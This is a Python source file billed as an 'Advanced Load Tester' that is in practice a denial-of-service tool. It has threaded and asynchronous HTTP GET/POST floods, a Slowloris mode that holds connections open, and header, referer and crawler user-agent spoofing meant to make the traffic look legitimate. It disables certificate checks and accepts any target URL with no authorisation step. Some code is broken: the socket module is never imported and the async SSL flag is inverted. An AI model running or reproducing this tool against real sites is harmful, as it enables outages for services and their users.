import argparse
import threading
import requests
import time
from urllib.parse import urlparse
import random
import json
from datetime import datetime
import sys
import signal
import ssl
from urllib3.util.ssl_ import create_urllib3_context
import asyncio
import aiohttp
import matplotlib.pyplot as plt
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg
import numpy as np
import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import os
from collections import deque
import csv

# Bypass SSL verification warnings
requests.packages.urllib3.disable_warnings()

class AdvancedStressEngine:
    def __init__(self):
        self.is_running = False
        self.threads = []
        self.async_tasks = []
        self.result = {
            'success': 0, 'fail': 0, 'timeout': 0, 
            'ssl_error': 0, 'connection_error': 0, 'rate_limit': 0
        }
        self.start_time = None
        self.request_timestamps = []
        self.detailed_logs = []
        self.performance_data = deque(maxlen=1000)  # Store performance metrics
        
    def worker(self, target_url, thread_id, requests_count, user_agents, timeout, 
               use_ssl_verify, delay, mode, post_data=None, keep_alive=True):
        session = requests.Session()
        
        # Configure session based on parameters
        if not use_ssl_verify:
            session.verify = False
            session.mount('https://', TLSAdapter())
        
        if not keep_alive:
            session.headers.update({'Connection': 'close'})
        
        # Prepare cookies for session simulation
        cookies = {}
        if random.random() > 0.7:  # 30% chance to simulate a logged-in user
            cookies['session_id'] = f"simulated_session_{random.randint(1000, 9999)}"
            cookies['user_id'] = f"user_{random.randint(100, 999)}"
        
        for i in range(requests_count):
            if not self.is_running:
                break
                
            try:
                # Enhanced headers with more randomization
                headers = {
                    'User-Agent': random.choice(user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': random.choice(['en-US,en;q=0.9', 'fr-FR,fr;q=0.8', 'de-DE,de;q=0.7']),
                    'Accept-Encoding': random.choice(['gzip, deflate, br', 'gzip, deflate']),
                    'Connection': 'keep-alive' if keep_alive else 'close',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': random.choice(['max-age=0', 'no-cache', 'no-store']),
                    'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-Site': random.choice(['none', 'same-origin', 'cross-site']),
                    'Sec-Fetch-User': '?1',
                    'DNT': random.choice(['1', '0']),
                    'TE': 'trailers'
                }
                
                # Add random referers and other headers to appear more legitimate
                if random.random() > 0.6:
                    headers['Referer'] = random.choice([
                        'https://www.google.com/',
                        'https://www.bing.com/',
                        'https://twitter.com/',
                        'https://www.facebook.com/',
                        'https://www.reddit.com/',
                        'https://www.linkedin.com/'
                    ])
                
                if random.random() > 0.8:
                    headers['Origin'] = random.choice([
                        'https://www.google.com',
                        'https://www.bing.com',
                        'https://twitter.com'
                    ])
                
                start_time = time.time()
                
                # Handle different request modes
                if mode == 'GET':
                    r = session.get(
                        target_url, 
                        headers=headers, 
                        timeout=timeout, 
                        allow_redirects=True,
                        stream=False,
                        cookies=cookies
                    )
                elif mode == 'POST':
                    # Prepare different types of POST data
                    if post_data is None:
                        # Generate random form data
                        form_data = {
                            'username': f'user{random.randint(1000, 9999)}',
                            'email': f'user{random.randint(1000, 9999)}@example.com',
                            'message': f'Test message {random.randint(1, 100)}',
                            'csrf_token': f'token_{random.randint(10000, 99999)}'
                        }
                        
                        # Randomly choose between form data and JSON
                        if random.random() > 0.5:
                            headers['Content-Type'] = 'application/json'
                            r = session.post(
                                target_url, 
                                json=form_data,
                                headers=headers, 
                                timeout=timeout, 
                                allow_redirects=True,
                                cookies=cookies
                            )
                        else:
                            r = session.post(
                                target_url, 
                                data=form_data,
                                headers=headers, 
                                timeout=timeout, 
                                allow_redirects=True,
                                cookies=cookies
                            )
                    else:
                        r = session.post(
                            target_url, 
                            data=post_data,
                            headers=headers, 
                            timeout=timeout, 
                            allow_redirects=True,
                            cookies=cookies
                        )
                elif mode == 'SLOWLORIS':
                    # Slowloris-style attack: open connection and send headers slowly
                    try:
                        # Create a raw socket connection
                        parsed_url = urlparse(target_url)
                        host = parsed_url.hostname
                        port = parsed_url.port or (443 if parsed_url.scheme == 'https' else 80)
                        
                        # Socket implementation for Slowloris (simplified)
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(timeout)
                        sock.connect((host, port))
                        
                        # Send partial headers
                        request_lines = [
                            f"GET {parsed_url.path or '/'} HTTP/1.1",
                            f"Host: {host}",
                            "User-Agent: " + random.choice(user_agents),
                            "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                            "Accept-Language: en-US,en;q=0.5",
                            "Connection: keep-alive"
                        ]
                        
                        # Send headers slowly
                        for line in request_lines:
                            sock.send(f"{line}\r\n".encode())
                            time.sleep(random.uniform(1, 5))  # Random delay between headers
                            
                        # Keep connection open
                        time.sleep(30)  # Hold connection for 30 seconds
                        sock.close()
                        
                        # Count as success for keeping connection open
                        self.result['success'] += 1
                        response_time = time.time() - start_time
                        self.request_timestamps.append((time.time(), 'slowloris_success', response_time))
                        self.detailed_logs.append({
                            'timestamp': datetime.now().isoformat(),
                            'thread_id': thread_id,
                            'request_id': i,
                            'status': 'slowloris_success',
                            'response_time': response_time,
                            'url': target_url,
                            'method': 'SLOWLORIS'
                        })
                        
                    except Exception as e:
                        self.result['fail'] += 1
                        self.request_timestamps.append((time.time(), 'slowloris_fail', 0))
                        self.detailed_logs.append({
                            'timestamp': datetime.now().isoformat(),
                            'thread_id': thread_id,
                            'request_id': i,
                            'status': 'slowloris_fail',
                            'error': str(e),
                            'url': target_url,
                            'method': 'SLOWLORIS'
                        })
                    
                    # Apply delay and continue to next iteration
                    if delay > 0:
                        time.sleep(delay)
                    continue
                
                end_time = time.time()
                response_time = end_time - start_time
                
                # Store performance data for graphing
                self.performance_data.append({
                    'time': end_time - self.start_time,
                    'rps': 1 / response_time if response_time > 0 else 0,
                    'latency': response_time,
                    'success': 1 if r.status_code == 200 else 0
                })
                
                # Detailed logging
                log_entry = {
                    'timestamp': datetime.now().isoformat(),
                    'thread_id': thread_id,
                    'request_id': i,
                    'status_code': r.status_code,
                    'response_time': response_time,
                    'url': target_url,
                    'method': mode,
                    'headers_sent': headers,
                    'cookies_sent': cookies
                }
                
                self.detailed_logs.append(log_entry)
                
                # Handle response status
                if r.status_code == 200:
                    self.result['success'] += 1
                    self.request_timestamps.append((end_time, 'success', response_time))
                    if thread_id == 0 and i % 20 == 0:
                        print(f"[+] Thread {thread_id}: Request {i+1} successful (Status: {r.status_code}, Time: {response_time:.2f}s)")
                elif r.status_code == 429:
                    self.result['rate_limit'] += 1
                    self.request_timestamps.append((end_time, 'rate_limit', response_time))
                    if thread_id == 0:
                        print(f"[!] Thread {thread_id}: Request {i+1} rate limited (Status: 429)")
                    # Slow down if we're being rate limited
                    time.sleep(2)
                elif 500 <= r.status_code < 600:
                    self.result['fail'] += 1
                    self.request_timestamps.append((end_time, 'server_error', response_time))
                    if thread_id == 0 and i % 10 == 0:
                        print(f"[-] Thread {thread_id}: Request {i+1} server error (Status: {r.status_code})")
                else:
                    self.result['fail'] += 1
                    self.request_timestamps.append((end_time, 'fail', response_time))
                    if thread_id == 0 and i % 25 == 0:
                        print(f"[-] Thread {thread_id}: Request {i+1} failed (Status: {r.status_code})")
                    
            except requests.exceptions.Timeout:
                self.result['timeout'] += 1
                self.request_timestamps.append((time.time(), 'timeout', 0))
                self.detailed_logs.append({
                    'timestamp': datetime.now().isoformat(),
                    'thread_id': thread_id,
                    'request_id': i,
                    'status': 'timeout',
                    'error': 'Request timeout',
                    'url': target_url,
                    'method': mode
                })
                if thread_id == 0 and i % 15 == 0:
                    print(f"[!] Thread {thread_id}: Request {i+1} timeout")
            except requests.exceptions.SSLError:
                self.result['ssl_error'] += 1
                self.request_timestamps.append((time.time(), 'ssl_error', 0))
                self.detailed_logs.append({
                    'timestamp': datetime.now().isoformat(),
                    'thread_id': thread_id,
                    'request_id': i,
                    'status': 'ssl_error',
                    'error': 'SSL error',
                    'url': target_url,
                    'method': mode
                })
                if thread_id == 0 and i % 15 == 0:
                    print(f"[!] Thread {thread_id}: Request {i+1} SSL error")
            except requests.exceptions.ConnectionError:
                self.result['connection_error'] += 1
                self.request_timestamps.append((time.time(), 'connection_error', 0))
                self.detailed_logs.append({
                    'timestamp': datetime.now().isoformat(),
                    'thread_id': thread_id,
                    'request_id': i,
                    'status': 'connection_error',
                    'error': 'Connection error',
                    'url': target_url,
                    'method': mode
                })
                if thread_id == 0 and i % 10 == 0:
                    print(f"[!] Thread {thread_id}: Request {i+1} connection error")
            except Exception as e:
                self.result['fail'] += 1
                self.request_timestamps.append((time.time(), 'error', 0))
                self.detailed_logs.append({
                    'timestamp': datetime.now().isoformat(),
                    'thread_id': thread_id,
                    'request_id': i,
                    'status': 'error',
                    'error': str(e),
                    'url': target_url,
                    'method': mode
                })
                if thread_id == 0 and i % 15 == 0:
                    print(f"[!] Thread {thread_id}: Request {i+1} error: {str(e)}")
            
            # Apply delay between requests if specified
            if delay > 0:
                time.sleep(delay)

    async def async_worker(self, target_url, session, worker_id, requests_count, user_agents, 
                          timeout, use_ssl_verify, delay, mode, post_data=None):
        """Asynchronous worker for high-performance requests"""
        for i in range(requests_count):
            if not self.is_running:
                break
                
            try:
                # Prepare headers and cookies (similar to threaded worker)
                headers = {
                    'User-Agent': random.choice(user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': random.choice(['en-US,en;q=0.9', 'fr-FR,fr;q=0.8', 'de-DE,de;q=0.7']),
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                }
                
                cookies = {}
                if random.random() > 0.7:
                    cookies['session_id'] = f"async_session_{random.randint(1000, 9999)}"
                
                start_time = time.time()
                
                # Make asynchronous request
                if mode == 'GET':
                    async with session.get(target_url, headers=headers, timeout=timeout, 
                                         ssl=not use_ssl_verify, cookies=cookies) as response:
                        end_time = time.time()
                        response_time = end_time - start_time
                        status = response.status
                elif mode == 'POST':
                    if post_data is None:
                        post_data = {'test_data': f'value_{random.randint(1, 100)}'}
                    
                    async with session.post(target_url, data=post_data, headers=headers, 
                                          timeout=timeout, ssl=not use_ssl_verify, 
                                          cookies=cookies) as response:
                        end_time = time.time()
                        response_time = end_time - start_time
                        status = response.status
                
                # Store performance data
                self.performance_data.append({
                    'time': end_time - self.start_time,
                    'rps': 1 / response_time if response_time > 0 else 0,
                    'latency': response_time,
                    'success': 1 if status == 200 else 0
                })
                
                # Update results
                if status == 200:
                    self.result['success'] += 1
                    self.request_timestamps.append((end_time, 'success', response_time))
                elif status == 429:
                    self.result['rate_limit'] += 1
                    self.request_timestamps.append((end_time, 'rate_limit', response_time))
                    await asyncio.sleep(2)  # Slow down if rate limited
                else:
                    self.result['fail'] += 1
                    self.request_timestamps.append((end_time, 'fail', response_time))
                
                # Detailed logging
                self.detailed_logs.append({
                    'timestamp': datetime.now().isoformat(),
                    'worker_id': worker_id,
                    'request_id': i,
                    'status_code': status,
                    'response_time': response_time,
                    'url': target_url,
                    'method': mode,
                    'type': 'async'
                })
                
            except asyncio.TimeoutError:
                self.result['timeout'] += 1
                self.request_timestamps.append((time.time(), 'timeout', 0))
            except aiohttp.ClientSSLError:
                self.result['ssl_error'] += 1
                self.request_timestamps.append((time.time(), 'ssl_error', 0))
            except aiohttp.ClientConnectionError:
                self.result['connection_error'] += 1
                self.request_timestamps.append((time.time(), 'connection_error', 0))
            except Exception as e:
                self.result['fail'] += 1
                self.request_timestamps.append((time.time(), 'error', 0))
                self.detailed_logs.append({
                    'timestamp': datetime.now().isoformat(),
                    'worker_id': worker_id,
                    'request_id': i,
                    'status': 'error',
                    'error': str(e),
                    'url': target_url,
                    'method': mode
                })
            
            # Apply delay if specified
            if delay > 0:
                await asyncio.sleep(delay)

    def start_attack(self, target_url, port, thread_count, requests_per_thread, 
                    timeout=5, use_ssl_verify=False, delay=0, mode='GET', 
                    post_data=None, keep_alive=True, async_mode=False):
        parsed = urlparse(target_url)
        
        # Ensure proper URL format
        if not parsed.scheme:
            if port == 443:
                target_url = f"https://{target_url}"
            else:
                target_url = f"http://{target_url}:{port}"
        elif parsed.scheme == "https" and port != 443:
            target_url = f"https://{parsed.netloc}:{port}{parsed.path}"
        
        self.is_running = True
        self.result = {
            'success': 0, 'fail': 0, 'timeout': 0, 
            'ssl_error': 0, 'connection_error': 0, 'rate_limit': 0
        }
        self.threads = []
        self.async_tasks = []
        self.start_time = time.time()
        self.request_timestamps = []
        self.detailed_logs = []
        self.performance_data.clear()
        
        # Realistic user agents
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Linux; Android 10; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
            'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
            'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)'
        ]
        
        print(f"[*] Starting advanced stress test on {target_url}")
        print(f"[*] Mode: {mode}, Async: {async_mode}, Threads/Workers: {thread_count}")
        print(f"[*] Requests per thread: {requests_per_thread}")
        print(f"[*] Total requests: {thread_count * requests_per_thread}")
        print(f"[*] Timeout: {timeout}s, SSL Verify: {use_ssl_verify}, Delay: {delay}s")
        print("[*] Press Ctrl+C to stop the attack\n")
        
        if async_mode:
            # Run asynchronous attack
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            
            async def run_async_attack():
                connector = aiohttp.TCPConnector(limit=0, ssl=not use_ssl_verify)
                async with aiohttp.ClientSession(connector=connector) as session:
                    tasks = []
                    for i in range(thread_count):
                        task = asyncio.create_task(
                            self.async_worker(target_url, session, i, requests_per_thread, 
                                            user_agents, timeout, use_ssl_verify, delay, mode, post_data)
                        )
                        tasks.append(task)
                    
                    self.async_tasks = tasks
                    await asyncio.gather(*tasks)
            
            # Run the async attack in a separate thread to not block the main thread
            def run_async():
                asyncio.run(run_async_attack())
            
            async_thread = threading.Thread(target=run_async)
            async_thread.daemon = True
            async_thread.start()
            self.threads.append(async_thread)
        else:
            # Run threaded attack
            for i in range(thread_count):
                t = threading.Thread(
                    target=self.worker, 
                    args=(target_url, i, requests_per_thread, user_agents, timeout, 
                          use_ssl_verify, delay, mode, post_data, keep_alive)
                )
                t.daemon = True
                t.start()
                self.threads.append(t)
        
        return target_url

    def stop_attack(self):
        self.is_running = False
        for t in self.threads:
            t.join(timeout=1.0)
        return self.result
    
    def get_stats(self):
        total = sum(self.result.values())
        success_rate = (self.result['success'] / total) * 100 if total > 0 else 0
        
        # Calculate requests per second
        current_time = time.time()
        elapsed = current_time - self.start_time if self.start_time else 0
        rps = total / elapsed if elapsed > 0 else 0
        
        return {
            'success': self.result['success'],
            'fail': self.result['fail'],
            'timeout': self.result['timeout'],
            'ssl_error': self.result['ssl_error'],
            'connection_error': self.result['connection_error'],
            'rate_limit': self.result['rate_limit'],
            'success_rate': success_rate,
            'total_requests': total,
            'rps': rps,
            'elapsed_time': elapsed
        }
    
    def generate_report(self, filename=None):
        """Generate detailed report with graphs"""
        if filename is None:
            filename = f"load_test_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
        
        # Create directory for report
        report_dir = f"{filename}_files"
        os.makedirs(report_dir, exist_ok=True)
        
        # Generate summary report
        stats = self.get_stats()
        report_data = {
            'summary': stats,
            'test_configuration': {
                'target_url': self.detailed_logs[0]['url'] if self.detailed_logs else 'Unknown',
                'start_time': datetime.fromtimestamp(self.start_time).isoformat() if self.start_time else 'Unknown',
                'end_time': datetime.now().isoformat(),
                'total_requests': stats['total_requests'],
                'duration': stats['elapsed_time']
            },
            'detailed_logs': self.detailed_logs[-1000:]  # Last 1000 entries
        }
        
        # Save JSON report
        with open(f"{report_dir}/{filename}.json", 'w') as f:
            json.dump(report_data, f, indent=2)
        
        # Save CSV report
        with open(f"{report_dir}/{filename}.csv", 'w', newline='') as f:
            if self.detailed_logs:
                fieldnames = self.detailed_logs[0].keys()
                writer = csv.DictWriter(f, fieldnames=fieldnames)
                writer.writeheader()
                writer.writerows(self.detailed_logs[-1000:])  # Last 1000 entries
        
        # Generate graphs if we have performance data
        if self.performance_data:
            self.generate_graphs(report_dir, filename)
        
        print(f"[*] Detailed report generated: {report_dir}/{filename}.{{json,csv}}")
        return f"{report_dir}/{filename}"

    def generate_graphs(self, report_dir, filename):
        """Generate performance graphs"""
        # Convert performance data to arrays for plotting
        times = [d['time'] for d in self.performance_data]
        rps_values = [d['rps'] for d in self.performance_data]
        latency_values = [d['latency'] * 1000 for d in self.performance_data]  # Convert to ms
        
        # Create RPS over time graph
        plt.figure(figsize=(10, 6))
        plt.plot(times, rps_values, 'b-')
        plt.title('Requests Per Second Over Time')
        plt.xlabel('Time (seconds)')
        plt.ylabel('RPS')
        plt.grid(True)
        plt.savefig(f"{report_dir}/{filename}_rps.png")
        plt.close()
        
        # Create latency over time graph
        plt.figure(figsize=(10, 6))
        plt.plot(times, latency_values, 'r-')
        plt.title('Latency Over Time')
        plt.xlabel('Time (seconds)')
        plt.ylabel('Latency (ms)')
        plt.grid(True)
        plt.savefig(f"{report_dir}/{filename}_latency.png")
        plt.close()
        
        # Create success rate pie chart
        stats = self.get_stats()
        labels = ['Success', 'Failure', 'Timeout', 'SSL Error', 'Connection Error', 'Rate Limited']
        sizes = [
            stats['success'], 
            stats['fail'], 
            stats['timeout'], 
            stats['ssl_error'], 
            stats['connection_error'],
            stats['rate_limit']
        ]
        
        # Filter out zero values
        filtered_labels = []
        filtered_sizes = []
        for label, size in zip(labels, sizes):
            if size > 0:
                filtered_labels.append(label)
                filtered_sizes.append(size)
        
        if filtered_sizes:
            plt.figure(figsize=(8, 8))
            plt.pie(filtered_sizes, labels=filtered_labels, autopct='%1.1f%%', startangle=90)
            plt.axis('equal')
            plt.title('Request Outcome Distribution')
            plt.savefig(f"{report_dir}/{filename}_outcomes.png")
            plt.close()

# Custom adapter to handle SSL issues
class TLSAdapter(requests.adapters.HTTPAdapter):
    def init_poolmanager(self, *args, **kwargs):
        ctx = create_urllib3_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        kwargs['ssl_context'] = ctx
        return super(TLSAdapter, self).init_poolmanager(*args, **kwargs)

def signal_handler(sig, frame):
    print("\n[*] Stopping attack...")
    engine.stop_attack()
    stats = engine.get_stats()
    
    print("\n" + "="*70)
    print("ADVANCED LOAD TEST SUMMARY")
    print("="*70)
    print(f"Target: {args.url}")
    print(f"Successful requests: {stats['success']}")
    print(f"Failed requests: {stats['fail']}")
    print(f"Timeout errors: {stats['timeout']}")
    print(f"SSL errors: {stats['ssl_error']}")
    print(f"Connection errors: {stats['connection_error']}")
    print(f"Rate limited requests: {stats['rate_limit']}")
    print(f"Success rate: {stats['success_rate']:.2f}%")
    print(f"Requests per second: {stats['rps']:.2f}")
    print(f"Elapsed time: {stats['elapsed_time']:.2f}s")
    print("="*70)
    
    # Generate detailed report
    if args.report:
        report_path = engine.generate_report()
        print(f"[*] Detailed report saved to: {report_path}")
    
    sys.exit(0)

def main():
    global engine, args
    
    parser = argparse.ArgumentParser(description='Advanced Load Tester 2025-2026')
    parser.add_argument('url', help='Target URL')
    parser.add_argument('-p', '--port', type=int, default=443, help='Target port (default: 443)')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Number of threads/workers (default: 10)')
    parser.add_argument('-r', '--requests', type=int, default=50, help='Requests per thread (default: 50)')
    parser.add_argument('-T', '--timeout', type=int, default=10, help='Request timeout in seconds (default: 10)')
    parser.add_argument('--no-ssl-verify', action='store_true', help='Disable SSL certificate verification')
    parser.add_argument('--delay', type=float, default=0.1, help='Delay between requests in seconds (default: 0.1)')
    parser.add_argument('--mode', choices=['GET', 'POST', 'SLOWLORIS'], default='GET', help='Attack mode (default: GET)')
    parser.add_argument('--async', dest='async_mode', action='store_true', help='Use asynchronous mode for higher performance')
    parser.add_argument('--no-keep-alive', action='store_true', help='Disable HTTP keep-alive')
    parser.add_argument('--report', action='store_true', help='Generate detailed report after test')
    
    args = parser.parse_args()
    
    # Register signal handler for Ctrl+C
    signal.signal(signal.SIGINT, signal_handler)
    
    engine = AdvancedStressEngine()
    engine.start_attack(
        args.url, 
        args.port, 
        args.threads, 
        args.requests, 
        args.timeout, 
        not args.no_ssl_verify, 
        args.delay, 
        args.mode,
        async_mode=args.async_mode,
        keep_alive=not args.no_keep_alive
    )
    
    # Keep the main thread alive and show periodic stats
    try:
        last_stats_time = time.time()
        while engine.is_running:
            time.sleep(2)
            stats = engine.get_stats()
            
            # Show stats every 10 seconds
            if time.time() - last_stats_time >= 10:
                print(f"\n[*] Current stats: {stats['success']} success, {stats['fail']} failed, "
                      f"{stats['timeout']} timeout, {stats['ssl_error']} SSL errors, "
                      f"{stats['connection_error']} connection errors, {stats['rate_limit']} rate limited, "
                      f"RPS: {stats['rps']:.2f}")
                last_stats_time = time.time()
            
            # Auto-stop if we've completed all requests
            max_requests = args.threads * args.requests
            if stats['total_requests'] >= max_requests:
                break
                
    except KeyboardInterrupt:
        pass
    
    # Print final stats
    signal_handler(None, None)

if __name__ == '__main__':
    main()